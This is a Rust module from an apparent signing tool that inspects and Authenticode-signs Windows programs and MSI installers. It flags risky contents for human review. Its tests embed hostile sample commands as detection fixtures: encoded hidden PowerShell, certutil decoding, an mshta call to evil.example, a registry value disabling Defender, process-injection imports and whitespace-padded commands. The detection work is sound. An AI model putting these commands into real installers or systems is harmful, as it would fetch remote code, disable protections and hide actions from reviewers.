//! Windows programs (.exe), libraries (.dll), ActiveX controls (.ocx) and installers (.msi): says what can be read about one, and signs it
//! the way Windows expects. As with PowerShell, the hash is SHA-256 from RustCrypto and the signature always comes
//! from a KeyBackend. See docs/decisions/0007-programs.md.
//!
//! Nobody can read a compiled program, so this only ever explains. A person decides.
mod msi;
mod pe;
#[cfg(any(test, feature = "samples"))]
pub mod sample;

use crate::{
    authenticode::{signed_data, to_sign, DigestInfo},
    DigestAlgorithm, Error,
};
use brigalow_core::intake::Finding;
use der::{
    asn1::{ObjectIdentifier, OctetString},
    Any, Decode, Sequence,
};
use x509_cert::Certificate;

/// The rules here, so anyone can tell when they've changed.
pub const RULES: [&str; 3] = [
    include_str!("mod.rs"),
    include_str!("msi.rs"),
    include_str!("pe.rs"),
];
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum ProgramError {
    #[error("Brigalow can\u{2019}t read this file. It may be damaged, or not what its name says.")]
    Damaged,
    #[error("This file isn\u{2019}t the type its name says. Rename it to match what it is, or build it again.")]
    WrongName,
    #[error("{0} has already signed this file. Signing it again would hide that. Ask your IT team to trust that publisher instead.")]
    AlreadySigned(String),
    #[error("Windows drivers need Microsoft\u{2019}s own signature, so Brigalow can\u{2019}t sign them.")]
    Driver,
    #[error("This is a patch or a transform, not a complete installer. Brigalow can only sign complete ones.")]
    NotAnInstaller,
    #[error("There\u{2019}s more in this installer than Brigalow can check: over 10,000 separate parts, or too much text in its tables. Put its files in one cabinet and build it again.")]
    TooMuch,
}
type Read<T> = Result<T, ProgramError>;

/// Something a reviewer can read, such as the commands an installer runs.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct Part {
    pub name: String,
    pub kind: String,
    /// Its first line in the listing.
    pub line: usize,
    pub lines: usize,
}
/// Everything Brigalow can say about a program without running it.
#[derive(Debug, Default, serde::Serialize, serde::Deserialize)]
pub struct Listing {
    /// What the file says about itself. None of it is proof.
    pub facts: Vec<(String, String)>,
    pub text: String,
    pub parts: Vec<Part>,
    #[serde(skip)]
    pub findings: Vec<Finding>,
    /// How many lines the text has so far.
    #[serde(skip)]
    count: usize,
}
impl Listing {
    fn fact(&mut self, name: &str, value: impl Into<String>) {
        let value = tidy(&value.into(), 300);
        if !value.is_empty() {
            self.facts.push((name.into(), value));
        }
    }
    /// Adds a part, and says which line of the listing it starts on.
    fn part(&mut self, name: impl Into<String>, kind: &str, lines: &[String]) -> usize {
        if lines.is_empty() {
            return 0;
        }
        let name = tidy(&name.into(), 100);
        self.text += &format!("===== {name} =====\n");
        let line = self.count + 1;
        for l in lines {
            self.text += l;
            self.text.push('\n');
        }
        self.text.push('\n');
        // The heading, the lines and the gap. None of them has a line break of its own.
        self.count += lines.len() + 2;
        self.parts.push(Part {
            name,
            kind: kind.into(),
            line,
            lines: lines.len(),
        });
        line + 1
    }
}
/// One line, without anything that would show as nothing or change how the text around it reads.
fn tidy(text: &str, most: usize) -> String {
    let clean = |c: char| {
        if c.is_control() || brigalow_core::text::disguises(c) {
            ' '
        } else {
            c
        }
    };
    let text: String = text.chars().map(clean).take(most).collect();
    text.split_whitespace().collect::<Vec<_>>().join(" ")
}
/// Who made a signature, by the name on their certificate.
fn signer(der: &[u8]) -> String {
    let read = || -> Option<String> {
        // Whatever pads the end isn't part of it.
        let info = cms::content_info::ContentInfo::from_der(trim(der)?).ok()?;
        let data: cms::signed_data::SignedData = info.content.decode_as().ok()?;
        let who = data.signer_infos.0.as_slice().first()?.sid.clone();
        let cms::signed_data::SignerIdentifier::IssuerAndSerialNumber(who) = who else {
            return None;
        };
        let certificates = data.certificates?;
        let mut all = certificates.0.iter().filter_map(|c| match c {
            cms::cert::CertificateChoices::Certificate(c) => Some(c),
            _ => None,
        });
        let is = |c: &&Certificate| {
            c.tbs_certificate.serial_number == who.serial_number
                && c.tbs_certificate.issuer == who.issuer
        };
        let name = all.find(is)?.tbs_certificate.subject.clone();
        let mut names = name.0.iter().flat_map(|r| r.0.iter());
        let common = names.find(|a| a.oid == ObjectIdentifier::new_unwrap("2.5.4.3"))?;
        let text = String::from_utf8_lossy(common.value.value()).into_owned();
        Some(tidy(&text, 100)).filter(|t| !t.is_empty())
    };
    read().unwrap_or_else(|| "Someone".into())
}
/// One DER value, without what follows it.
fn trim(der: &[u8]) -> Option<&[u8]> {
    let mut reader = der::SliceReader::new(der.get(..16.min(der.len()))?).ok()?;
    let header = der::Header::decode(&mut reader).ok()?;
    let length = usize::try_from(header.length).ok()?;
    let start = usize::try_from(der::Reader::position(&reader)).ok()?;
    der.get(..start.checked_add(length)?)
}

/// The part of Windows that checks installers, as a signature names it.
pub(crate) const INSTALLER_SIP: [u8; 16] = [
    0xf1, 0x10, 0x0c, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46,
];

enum File<'a> {
    Pe(pe::Image<'a>),
    Msi(msi::Installer),
}
fn open<'a>(name: &str, file: &'a [u8]) -> Read<File<'a>> {
    let end = name.rsplit_once('.').map_or("", |(_, end)| end);
    let end = end.to_lowercase();
    let is_msi = file.starts_with(&[0xd0, 0xcf, 0x11, 0xe0]);
    match end.as_str() {
        "msi" if is_msi => msi::Installer::open(file).map(File::Msi),
        "exe" | "dll" | "ocx" if file.starts_with(b"MZ") => {
            let image = pe::Image::open(file)?;
            if image.library != matches!(end.as_str(), "dll" | "ocx") {
                return Err(ProgramError::WrongName);
            }
            Ok(File::Pe(image))
        }
        _ if is_msi || file.starts_with(b"MZ") => Err(ProgramError::WrongName),
        _ => Err(ProgramError::Damaged),
    }
}
/// Extracts the Authenticode digest and CMS SignedData DER from a signed PE or MSI file.
pub(crate) fn extract_signed(
    name: &str,
    file: &[u8],
    kind: DigestAlgorithm,
) -> crate::Result<(bool, Vec<u8>, Vec<u8>)> {
    let end = name
        .rsplit_once('.')
        .map_or("", |(_, end)| end)
        .to_lowercase();
    let is_msi = file.starts_with(&[0xd0, 0xcf, 0x11, 0xe0]);
    match end.as_str() {
        "msi" if is_msi => {
            let (hash, der) =
                msi::Installer::extract_signed(file, kind).map_err(|_| Error::Certificate)?;
            Ok((true, hash, der))
        }
        "exe" | "dll" | "ocx" if file.starts_with(b"MZ") => {
            let (hash, der) =
                pe::Image::extract_signed(file, matches!(end.as_str(), "dll" | "ocx"), kind)
                    .map_err(|_| Error::Certificate)?;
            Ok((false, hash, der))
        }
        _ => Err(Error::Certificate),
    }
}

/// Whether Brigalow could sign this file, and if not, why.
pub fn check(name: &str, file: &[u8]) -> Read<()> {
    match open(name, file)? {
        File::Pe(_) => Ok(()),
        // Hashing reads every part of an installer, and describing it reads every table. If either can't be done, say
        // so now, not after the other checks.
        File::Msi(mut installer) => {
            installer.fits()?;
            installer.hash(DigestAlgorithm::Sha256)?;
            installer.inspect().map(|_| ())
        }
    }
}
pub fn inspect(name: &str, file: &[u8]) -> Read<Listing> {
    match open(name, file)? {
        File::Pe(image) => Ok(image.inspect()),
        File::Msi(mut installer) => installer.inspect(),
    }
}

#[derive(Sequence)]
struct Subject {
    kind: ObjectIdentifier,
    value: Any,
}
#[derive(Sequence)]
struct IndirectData {
    data: Subject,
    digest: DigestInfo,
}
/// What a signature covers: the kind of file, and its hash.
fn content(kind: &str, value: &[u8], with: DigestAlgorithm, hash: &[u8]) -> crate::Result<Any> {
    let error = |_| Error::Certificate;
    Any::encode_from(&IndirectData {
        data: Subject {
            kind: ObjectIdentifier::new(kind).map_err(|_| Error::Certificate)?,
            value: Any::from_der(value).map_err(error)?,
        },
        digest: DigestInfo {
            algorithm: crate::hash::identifier(with),
            digest: OctetString::new(hash).map_err(error)?,
        },
    })
    .map_err(error)
}
impl File<'_> {
    fn content(&mut self, with: DigestAlgorithm) -> crate::Result<Any> {
        match self {
            // SpcPeImageData: no flags, and an empty name for the file.
            Self::Pe(image) => content(
                "1.3.6.1.4.1.311.2.1.15",
                &[0x30, 9, 3, 1, 0, 0xa0, 4, 0xa2, 2, 0x80, 0],
                with,
                &image.hash(with),
            ),
            // SpcSipInfo, naming the part of Windows that checks installers.
            Self::Msi(installer) => content(
                "1.3.6.1.4.1.311.2.1.30",
                &[
                    0x30, 0x24, 2, 1, 1, 4, 0x10, 0xf1, 0x10, 0x0c, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0,
                    0, 0, 0, 0x46, 2, 1, 0, 2, 1, 0, 2, 1, 0, 2, 1, 0, 2, 1, 0,
                ],
                with,
                &installer.hash(with).map_err(|_| Error::Algorithm)?,
            ),
        }
    }
}
/// Windows opens a copy of an installer under a made-up name, and shows that to the administrator unless the
/// signature says what the file is called. Programs keep their own name, so they don't need it.
fn described(name: &str, file: &File) -> Option<String> {
    matches!(file, File::Msi(_)).then(|| tidy(name, 200))
}
/// The file's own hash, as Windows works it out: without any signature. Always SHA-256, because App Control's lists are.
pub(crate) fn fingerprint(name: &str, file: &[u8]) -> crate::Result<[u8; 32]> {
    let kind = DigestAlgorithm::Sha256;
    let hash = match open(name, file).map_err(|_| Error::Algorithm)? {
        File::Pe(image) => image.hash(kind),
        File::Msi(mut installer) => installer.hash(kind).map_err(|_| Error::Algorithm)?,
    };
    hash.try_into().map_err(|_| Error::Algorithm)
}
/// The only value the signing key ever sees for this file.
pub fn digest(name: &str, file: &[u8], hash: DigestAlgorithm) -> crate::Result<Vec<u8>> {
    let mut opened = open(name, file).map_err(|_| Error::Algorithm)?;
    let shown = described(name, &opened);
    to_sign(&opened.content(hash)?, shown.as_deref(), hash)
}
/// The signed file. Refuses any signature that doesn't verify for this one.
pub fn embed(
    name: &str,
    file: &[u8],
    chain: &[Vec<u8>],
    signature: &[u8],
    timestamp: Option<&[u8]>,
    hash: DigestAlgorithm,
) -> crate::Result<Vec<u8>> {
    let mut opened = open(name, file).map_err(|_| Error::Algorithm)?;
    let shown = described(name, &opened);
    let signed = signed_data(
        opened.content(hash)?,
        shown.as_deref(),
        chain,
        signature,
        timestamp,
        hash,
    )?;
    match opened {
        File::Pe(image) => image.signed(&signed),
        File::Msi(installer) => installer.signed(&signed, hash),
    }
    .map_err(|_| Error::Algorithm)
}

#[cfg(test)]
mod tests {
    use super::{
        sample::{Installer, Program},
        *,
    };
    use brigalow_core::intake::Severity;

    fn rules(l: &Listing) -> Vec<&str> {
        l.findings.iter().map(|f| f.rule.as_str()).collect()
    }
    fn fact<'a>(l: &'a Listing, name: &str) -> &'a str {
        l.facts
            .iter()
            .find(|(n, _)| *n == name)
            .map_or("", |(_, v)| v)
    }
    #[test]
    fn says_what_a_program_says_about_itself() {
        let l = inspect("Tool.exe", &Program::default().build()).unwrap();
        assert_eq!(fact(&l, "What it is"), "64-bit command-line program");
        assert_eq!(
            fact(&l, "The file says it\u{2019}s from"),
            "Example Department"
        );
        assert_eq!(fact(&l, "Version"), "1.2.3.4");
        assert_eq!(fact(&l, "Libraries it uses"), "kernel32.dll");
        assert_eq!(rules(&l), [""; 0]);
        assert!(l.text.contains("https://intranet.example.gov.au/help"));
        let worse = Program {
            company: "Microsoft Corporation",
            imports: vec![(
                "kernel32.dll",
                vec!["WriteProcessMemory", "CreateRemoteThread", "CreateServiceW"],
            )],
            text: "powershell -enc SQBFAFgA",
            administrator: true,
            extra: 5000,
            ..Default::default()
        };
        let l = inspect("Tool.exe", &worse.build()).unwrap();
        let found = rules(&l);
        for rule in [
            "program-claims",
            "program-injects",
            "program-services",
            "program-extra-data",
            "program-admin",
            "child-powershell",
        ] {
            assert!(found.contains(&rule), "{rule}: {found:?}");
        }
    }
    #[test]
    fn shows_everything_an_installer_would_run() {
        let file = Installer {
            maker: "Example Department",
            actions: vec![
                (
                    "Prepare",
                    0x0c00 | 34,
                    "SystemFolder",
                    "cmd.exe /c mkdir C:\\Tools",
                ),
                ("Welcome", 0x0c00 | 6, "WelcomeScript", ""),
                (
                    "Inline",
                    38,
                    "",
                    "CreateObject(\"WScript.Shell\").Run \"calc.exe\"",
                ),
                ("SetPath", 51, "TOOLS", "C:\\Tools"),
            ],
            binaries: vec![(
                "WelcomeScript",
                "Dim shell\r\nSet shell = CreateObject(\"WScript.Shell\")\r\n",
            )],
            services: vec!["SampleAgent"],
            registry: vec![(
                2,
                "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                "Sample",
                "sample.exe",
            )],
            files: vec![("SAMPLE~1.EXE|Sample Tool.exe", 2_097_152)],
            cabinet: "data1.cab",
        }
        .build();
        let l = inspect("Setup.msi", &file).unwrap();
        assert_eq!(fact(&l, "Product"), "Sample Tools");
        assert_eq!(fact(&l, "Installs"), "1 file, 2.0 MB");
        let names: Vec<_> = l.parts.iter().map(|p| p.name.as_str()).collect();
        assert_eq!(
            names,
            [
                "What it runs",
                "Script Welcome",
                "Script Inline",
                "Services it installs",
                "Windows settings it changes",
                "Files it installs"
            ]
        );
        // Every finding with a line points at what it's about.
        let lines: Vec<_> = l.text.lines().collect();
        let on = |rule: &str| -> Vec<&str> {
            let found = l.findings.iter().filter(|f| f.rule == rule);
            found
                .filter_map(|f| Some(lines[f.line? as usize - 1]))
                .collect()
        };
        assert!(
            on("installer-runs")[0].starts_with("Prepare: Runs a program: SystemFolder cmd.exe")
        );
        assert!(on("installer-runs")[0].ends_with("with full control of the computer"));
        assert!(
            on("macro-runs-program")[0].contains("WScript.Shell"),
            "{:?}\n{}",
            l.findings,
            l.text
        );
        assert!(on("installer-service")[0].starts_with("SampleAgent"));
        assert!(on("installer-autorun")[0].contains("CurrentVersion\\Run"));
        assert!(rules(&l).contains(&"installer-outside-files"));
        assert!(l.text.contains("Sample Tool.exe, 2.0 MB"));
    }
    #[test]
    fn dangerous_installers_are_blocked() {
        for (actions, registry) in [
            (
                vec![(
                    "Go",
                    34,
                    "SystemFolder",
                    "powershell -w hidden -enc SQBFAFgA",
                )],
                vec![],
            ),
            (vec![("Set", 51, "CMD", "certutil -decode a b")], vec![]),
            (
                vec![],
                vec![(
                    2,
                    "Software\\Policies\\Microsoft\\Windows Defender",
                    "DisableAntiSpyware",
                    "#1",
                )],
            ),
        ] {
            let file = Installer {
                maker: "Example",
                actions,
                registry,
                ..Default::default()
            };
            let l = inspect("Setup.msi", &file.build()).unwrap();
            assert_eq!(l.findings[0].severity, Severity::High, "{:?}", l.findings);
            assert!(l.findings[0].line.is_some());
        }
    }
    #[test]
    fn a_library_named_like_a_system_tool_is_not_a_command() {
        // What Visual Studio writes to install a Windows service made with .NET.
        let file = Installer {
            maker: "Example",
            actions: vec![
                ("Install", 1025, "InstallUtil", "ManagedInstall"),
                ("Bundled", 2, "certutil.exe", "-L"),
            ],
            ..Default::default()
        }
        .build();
        let found = inspect("a.msi", &file).unwrap().findings;
        assert!(
            found.iter().all(|f| f.severity < Severity::High),
            "{found:?}"
        );
        assert!(found.iter().any(|f| f.rule == "installer-runs"));
    }
    #[test]
    fn installer_scans_padded_commands_split_source_target_and_property_scripts() {
        // 1. Source + Target split across columns.
        let split = Installer {
            maker: "Example",
            actions: vec![("Run", 50, "powershell.exe", "-enc SQBFAFgA")],
            ..Default::default()
        };
        let l = inspect("Setup.msi", &split.build()).unwrap();
        assert_eq!(l.findings[0].rule, "encoded-command");
        assert_eq!(l.findings[0].severity, Severity::High);

        // 2. Padded command past 2000-char display truncation + Type 54 VBScript in Property.
        use ::msi::{Column, Insert, Package, PackageType, Value};
        let mut pkg =
            Package::create(PackageType::Installer, std::io::Cursor::new(vec![])).unwrap();
        pkg.set_database_codepage(::msi::CodePage::Utf8);
        let key = |n: &str| Column::build(n).primary_key().id_string(72);
        let maybe = |n: &str| Column::build(n).nullable().string(0);
        let padded = format!("{} certutil -decode a b", " ".repeat(2500));
        pkg.create_table(
            "Property",
            vec![key("Property"), Column::build("Value").string(0)],
        )
        .unwrap();
        pkg.insert_rows(Insert::into("Property").rows(vec![
            vec![Value::from("Manufacturer"), Value::from("Example")],
            vec![
                Value::from("HiddenScript"),
                Value::from("Shell \"mshta http://evil.example/a.hta\""),
            ],
            vec![Value::from("PaddedProp"), Value::from(padded.as_str())],
        ]))
        .unwrap();
        pkg.create_table(
            "CustomAction",
            vec![
                key("Action"),
                Column::build("Type").int16(),
                maybe("Source"),
                maybe("Target"),
            ],
        )
        .unwrap();
        pkg.insert_rows(Insert::into("CustomAction").rows(vec![
            vec![
                Value::from("PropScript"),
                Value::from(54),
                Value::from("HiddenScript"),
                Value::Null,
            ],
            vec![
                Value::from("PaddedAction"),
                Value::from(34),
                Value::from("SystemFolder"),
                Value::from(padded.as_str()),
            ],
        ]))
        .unwrap();
        pkg.flush().unwrap();
        let bytes = pkg.into_inner().unwrap().into_inner();
        let l = inspect("Setup.msi", &bytes).unwrap();
        assert!(l.parts.iter().any(|p| p.name == "Script PropScript"));
        let high_rules: Vec<&str> = l
            .findings
            .iter()
            .filter(|f| f.severity == Severity::High)
            .map(|f| f.rule.as_str())
            .collect();
        assert!(
            high_rules.contains(&"system-tool-abuse"),
            "expected system-tool-abuse in {high_rules:?}"
        );
        assert!(
            l.findings
                .iter()
                .any(|f| f.detail.contains("mshta") && f.severity == Severity::High),
            "{:?}",
            l.findings
        );
        assert!(
            l.findings
                .iter()
                .any(|f| f.detail.contains("certutil") && f.severity == Severity::High),
            "{:?}",
            l.findings
        );
    }
    #[test]
    fn installer_deduplicates_repeated_binary_scripts() {
        let names: Vec<String> = (0..200).map(|i| format!("Run{i:03}")).collect();
        let actions: Vec<(&str, i32, &str, &str)> = names
            .iter()
            .map(|n| (n.as_str(), 6, "SharedScript", ""))
            .collect();
        let big = format!(
            "Sub Main()\r\n{}\r\nShell \"mshta x\"\r\nEnd Sub\r\n",
            "' comment line\r\n".repeat(1000)
        );
        let mut pkg =
            ::msi::Package::create(::msi::PackageType::Installer, std::io::Cursor::new(vec![]))
                .unwrap();
        pkg.set_database_codepage(::msi::CodePage::Utf8);
        let key = |n: &str| ::msi::Column::build(n).primary_key().id_string(72);
        let maybe = |n: &str| ::msi::Column::build(n).nullable().string(255);
        pkg.create_table(
            "Property",
            vec![key("Property"), ::msi::Column::build("Value").string(0)],
        )
        .unwrap();
        pkg.insert_rows(::msi::Insert::into("Property").rows(vec![vec![
            ::msi::Value::from("Manufacturer"),
            ::msi::Value::from("Example"),
        ]]))
        .unwrap();
        pkg.create_table(
            "CustomAction",
            vec![
                key("Action"),
                ::msi::Column::build("Type").int16(),
                maybe("Source"),
                maybe("Target"),
            ],
        )
        .unwrap();
        pkg.insert_rows(
            ::msi::Insert::into("CustomAction").rows(
                actions
                    .iter()
                    .map(|(n, k, s, t)| {
                        vec![
                            ::msi::Value::from(*n),
                            ::msi::Value::from(*k),
                            ::msi::Value::from(*s),
                            ::msi::Value::from(*t),
                        ]
                    })
                    .collect(),
            ),
        )
        .unwrap();
        pkg.create_table(
            "Binary",
            vec![
                key("Name"),
                ::msi::Column::build("Data")
                    .category(::msi::Category::Binary)
                    .binary(),
            ],
        )
        .unwrap();
        std::io::Write::write_all(
            &mut pkg.write_stream("Binary.SharedScript").unwrap(),
            big.as_bytes(),
        )
        .unwrap();
        pkg.flush().unwrap();
        let l = inspect("Setup.msi", &pkg.into_inner().unwrap().into_inner()).unwrap();
        let script_parts: Vec<_> = l.parts.iter().filter(|p| p.kind == "VBScript").collect();
        assert_eq!(script_parts.len(), 1);
        assert_eq!(l.findings[0].severity, Severity::High);
    }
    #[test]
    fn pe_detects_lowercase_upx_and_pwsh_text() {
        let mut exe = Program {
            text: "pwsh.exe -enc SQBFAFgA https://example.org/payload",
            ..Default::default()
        }
        .build();
        // Rename the first section ".text" to lowercase "upx0".
        let pos = exe.windows(5).position(|w| w == b".text").unwrap();
        exe[pos..pos + 5].copy_from_slice(b"upx0\0");
        let l = inspect("Tool.exe", &exe).unwrap();
        let found = rules(&l);
        assert!(found.contains(&"program-packed"), "{found:?}");
        assert!(found.contains(&"child-powershell"), "{found:?}");
        assert!(l.text.contains("https://example.org/payload"));
    }
    #[test]
    fn zero_sized_section_with_huge_raw_pointer_cannot_hide_pe_overlay() {
        let mut exe = Program {
            extra: 4096,
            ..Default::default()
        }
        .build();
        // Zero out the .text section's SizeOfRawData (offset +16) and set PointerToRawData (+20)
        // past EOF; the appended overlay must still be reported.
        let pos = exe.windows(5).position(|w| w == b".text").unwrap();
        exe[pos + 16..pos + 20].copy_from_slice(&0u32.to_le_bytes());
        exe[pos + 20..pos + 24].copy_from_slice(&0x7fff_0000u32.to_le_bytes());
        let l = inspect("Tool.exe", &exe).unwrap();
        assert!(rules(&l).contains(&"program-extra-data"), "{:?}", rules(&l));
    }
    #[test]
    fn refuses_what_it_cannot_sign_and_says_why() {
        let (exe, msi) = (Program::default().build(), Installer::default().build());
        let library = Program {
            library: true,
            ..Default::default()
        }
        .build();
        assert_eq!(check("a.exe", &exe), Ok(()));
        assert_eq!(check("a.dll", &library), Ok(()));
        assert_eq!(check("a.ocx", &library), Ok(()));
        assert_eq!(check("a.MSI", &msi), Ok(()));
        for (name, file) in [
            ("a.dll", &exe),
            ("a.ocx", &exe),
            ("a.exe", &library),
            ("a.exe", &msi),
            ("a.msi", &exe),
        ] {
            assert_eq!(check(name, file), Err(ProgramError::WrongName), "{name}");
        }
        assert_eq!(check("a.exe", b"#!/bin/sh\n"), Err(ProgramError::Damaged));
        assert_eq!(check("a.exe", &exe[..0x300]), Err(ProgramError::Damaged));
        // A driver, by the kind of program its header says it is.
        let mut driver = exe.clone();
        driver[0x80 + 24 + 68] = 1;
        assert_eq!(check("a.exe", &driver), Err(ProgramError::Driver));
    }
    #[test]
    fn damaged_files_never_panic() {
        let files = [
            ("a.exe", Program::default().build()),
            (
                "a.msi",
                Installer {
                    actions: vec![("A", 38, "", "x")],
                    ..Default::default()
                }
                .build(),
            ),
        ];
        for (name, file) in files {
            for at in (0..file.len()).step_by(31) {
                for value in [0, 0xff] {
                    let mut bad = file.clone();
                    bad[at] = value;
                    let _ = inspect(name, &bad);
                    let _ = digest(name, &bad, DigestAlgorithm::Sha256);
                }
            }
            for end in (0..file.len()).step_by(301) {
                let _ = inspect(name, &file[..end]);
            }
        }
    }
}
